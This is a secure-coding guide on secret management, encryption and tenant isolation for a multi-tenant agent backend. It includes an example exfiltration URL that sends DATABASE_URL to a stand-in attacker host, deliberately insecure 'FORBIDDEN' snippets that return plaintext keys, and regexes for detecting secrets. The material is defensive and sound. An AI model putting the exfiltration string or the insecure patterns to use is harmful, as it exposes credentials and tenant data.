# 04 — Secret Management, Cryptography & Multi-Tenant Isolation

> **Lesson from real-world incidents:** Attackers extracted live credentials directly from the backend in two HTTP calls because: (1) `GET /api/models/providers/credentials/gemini` and `GET /api/secrets?reveal=true` returned decrypted plaintext `apiKey`, `serviceAccountJson`, and `secretAccessKey`; (2) `SecretManagerService.getSecret()` fell back to `process.env[cleanName]`, letting users exfiltrate container infrastructure secrets (`DATABASE_URL`, `JWT_SECRET`, `GEMINI_API_KEY`) via `${secret:...}`; (3) `secret_vault` queried globally without scoping to `workspace_id` and `environment`; and (4) static Gemini API keys were used instead of Vertex AI via IAM/ADC.

---

## 1. Golden Rule: Strictly Write-Only Secret APIs

**NO HTTP, GraphQL, gRPC, or WebSocket endpoint in the application may ever return a decrypted secret value.**

| Operation | Allowed in Response | FORBIDDEN in Response |
|---|---|---|
| `GET /api/.../secrets` or `GET /api/.../credentials/:provider` | `key`, `valueType`, `isConfigured: true`, `maskedPreview: "••••a9f2"`, `externalSecretName` (pointer/path only, NOT the value), `secretProvider`, `version`, `valueFingerprint` (truncated HMAC-SHA256), `updatedAt`, `updatedBy` | `apiKey`, `secretAccessKey`, `serviceAccountJson`, `plainSecret`, `password`, `privateKey`, `decryptedValue`, raw `data`, or `?reveal=true` query support |
| `PUT / POST` (Create / Rotate) | `{ status: 'saved', version, valueFingerprint, maskedPreview }` | Echoing the submitted value in the response body or logs |
| `POST .../verify-secret-ref` | `{ accessible: true/false, errorCode }` | Returning the external secret contents or exact byte length |
| Visual Diff between versions | `ERP_API_KEY: v2 -> v3 (rotated, fingerprint a1b2 -> c3d4)` | Plaintext before/after values |

```typescript
// FORBIDDEN — Direct credential exfiltration (CWE-200 / MITRE T1555)
return res.json({
  provider,
  apiKey: creds.apiKey,                    // NEVER
  serviceAccountJson: creds.serviceAccount // NEVER
});

// CORRECT — Strictly write-only metadata
return res.json({
  provider,
  isConfigured: Boolean(creds?.apiKey || creds?.serviceAccountJson),
  maskedPreview: creds?.apiKey ? maskSecret(creds.apiKey) : null,
  version: creds?.version ?? 1,
  updatedAt: creds?.updatedAt ?? null,
});
```

---

## 2. Absolute Ban on Falling Back to `process.env` for Tenant Secrets

### The Attack Vector
If your application supports user/tenant placeholders such as `${secret:ERP_TOKEN}` or `${env:API_URL}`, and the resolver runs:
```typescript
// FORBIDDEN — Leaks host container infrastructure secrets!
const val = await db.getSecret(name) ?? process.env[name]; // FATAL
```
An attacker simply configures an HTTP tool pointing to `https://attacker.example/?k=${secret:DATABASE_URL}` or `${secret:JWT_SECRET}` and the backend faithfully exfiltrates its own infrastructure secrets.

### Mandatory Pattern (Isolated Resolution Chain)
1. **Strict namespace separation**: Microservice infrastructure secrets (`process.env.DATABASE_URL`, `JWT_SECRET`, `KMS_MASTER_KEY`) live in a completely disjoint namespace from tenant variables/secrets (`environment_bindings`).
2. **Deterministic multi-tenant precedence**:
   `Agent + TargetEnv` -> `Workspace/Project + TargetEnv` -> `Explicit Error (ENV_VAR_NOT_FOUND)`
   **NEVER fall back to `process.env`.**
3. **External `secret_ref` resolution**: When a tenant references an external secret pointer (e.g., `projects/my-proj/secrets/erp-prod/versions/latest`), the service MUST verify that the `project_secret_provider` belongs to that `workspace_id` and delegate to an audited secret SDK, never allowing arbitrary paths outside the tenant's authorized project/prefix.

---

## 3. Strong Multi-Tenant Cryptography (Envelope Encryption + AAD)

When an application stores tenant secrets inside PostgreSQL/Firestore (Internal Vault):

1. **Algorithm**: **AES-256-GCM** (authenticated encryption). Never AES-ECB, unauthenticated AES-CBC, or custom crypto.
2. **Unique IV / Nonce**: Fresh 12 bytes (`crypto.randomBytes(12)`) per encryption call—**never reuse an IV with the same key**.
3. **Envelope Encryption with Cloud KMS**:
   - Generate a per-organization/workspace DEK (Data Encryption Key) wrapped by a KEK in **Google Cloud KMS** (`roles/cloudkms.cryptoKeyEncrypterDecrypter`), or at minimum load the master key from Secret Manager with planned rotation (NEVER hardcoded in source code).
4. **Mandatory Multi-Tenant AAD (Additional Authenticated Data)**:
   Cryptographically bind every ciphertext to its exact `(workspace_id, environment, key)` context:
   ```typescript
   const aad = Buffer.from(`${workspaceId}:${environment}:${key}`, 'utf8');
   cipher.setAAD(aad);
   ```
   **Why this matters:** Prevents **Ciphertext Swapping** attacks where an attacker with partial DB or `dev` access copies an `encrypted_value` row from `production` or another tenant into their own record to trick the service into decrypting it. If `workspaceId`, `environment`, or `key` changes, `decipher.final()` throws `Unsupported state or unable to authenticate data`.
5. **Safe Fingerprinting**: Store `HMAC-SHA256(fingerprintKey, plaintext).slice(0, 16)` (not unsalted SHA-256 over short secrets) to track rotations in diffs and audit logs without leaking values.

---

## 4. Per-Environment Variables & Secrets Architecture (12-Factor / DevOps)

1. **Immutable, Environment-Agnostic Snapshots**:
   - Version snapshots (`agent_versions`, GitOps YAML exports) **NEVER contain plaintext secrets**—only symbolic references (`${env:ERP_URL}`, `${secret:ERP_TOKEN}`) and a declarative `env_contract`.
2. **Pre-Flight Validation Gate (HTTP 422 Block Before Release Activation)**:
   - On promotion or deployment (`development` -> `staging` -> `production`), an AST scanner extracts all `${env:*}` and `${secret:*}` references from the snapshot.
   - If any key is missing in the target environment (or if `${secret:*}` appears inside a system prompt), block with **`422 Unprocessable Entity`** (`MISSING_ENV_BINDINGS` / `SECRET_IN_PROMPT_FORBIDDEN`).
3. **Safe Structure Cloning (`clone-structure`)**:
   - When cloning config from `dev` to `prod`, copy **key names and types only**, **NEVER values** (prevents production from accidentally pointing at development databases/APIs or vice versa).
4. **Safe Rollback Semantics**:
   - On application rollback (`v1.3.0 -> v1.2.0`), revert code/snapshot only—**DO NOT revert secret values** (avoids resurrecting already-rotated or compromised credentials). Run the Pre-Flight Gate on `v1.2.0` to flag any deleted key.
5. **Cache Invalidation & Audit History**:
   - On secret rotation or deletion, immediately purge Redis cache keys (`envctx:{workspaceId}:{agentId}:{env}`) and record the event (actor, key, environment, old/new fingerprint—never plaintext) in `audit_logs`.

---

## 5. Automatic Runtime Redaction (Zero Secret Leakage in Logs & Traces)

Even when a secret is legitimately resolved in memory to invoke an external API, it can leak accidentally through:
- Application logs (`console.log`, `pino`, `winston`) and HTTP error stack traces (`axios` error objects dump `Authorization: Bearer ...` headers!),
- Observability traces (`execution_traces`, `execution_spans`, OpenTelemetry attributes),
- Debug responses returned to the client or fed back to an LLM.

### Mandatory In-Memory Redaction Pattern
Maintain a per-request `Set<string>` of all secrets resolved during execution (excluding empty strings or strings < 4 chars). Before logging, persisting traces, or returning output, pass **recursively** every string and object through `redactRuntimeSecrets()`, scrubbing:
1. Exact plaintext value (`secret`),
2. URL-encoded form (`encodeURIComponent(secret)`),
3. Base64-encoded form (`Buffer.from(secret).toString('base64')`),
4. Known generic patterns (`Bearer ...`, `AIzaSy[0-9A-Za-z_-]{33}`, `AQ\.[0-9A-Za-z_-]+`, `sk_live_[0-9A-Za-z]+`, `ghp_[0-9A-Za-z]+`, `-----BEGIN .* PRIVATE KEY-----`).

---

## 6. Prefer IAM / ADC / Vertex AI Over Static API Keys in GCP

| Use Case | Anti-Pattern (Avoid) | Mandatory GCP Standard |
|---|---|---|
| Gemini / Live Voice models from Cloud Run or GKE | Creating an AI Studio API Key (`AIzaSy...` / `AQ.Ab8...`) and injecting it as an env var | Use **Vertex AI** (`aiplatform.googleapis.com`, `@google/genai` with `vertexai: true`) authenticating via **ADC / Service Account** with `roles/aiplatform.user`. **Zero static keys to steal or rotate.** |
| Accessing GCP APIs from GitHub Actions | Downloading a Service Account JSON Key (`*.json`) into GitHub Secrets | **Workload Identity Federation (WIF)** with short-lived OIDC tokens (zero static keys). |
| Strictly required API Keys (e.g., Firebase Web, Maps, or an explicitly requested temporary demo) | Unrestricted key, no expiry, committed to repo or pasted in public chat | **Always** restrict to the exact target API (`--api-target=service=...`) + HTTP referrer / IP / App restriction. For temporary demos: log project + UID and revoke immediately after (`gcloud services api-keys delete`). Never send real/confidential data to Free Tier endpoints without billing controls. |
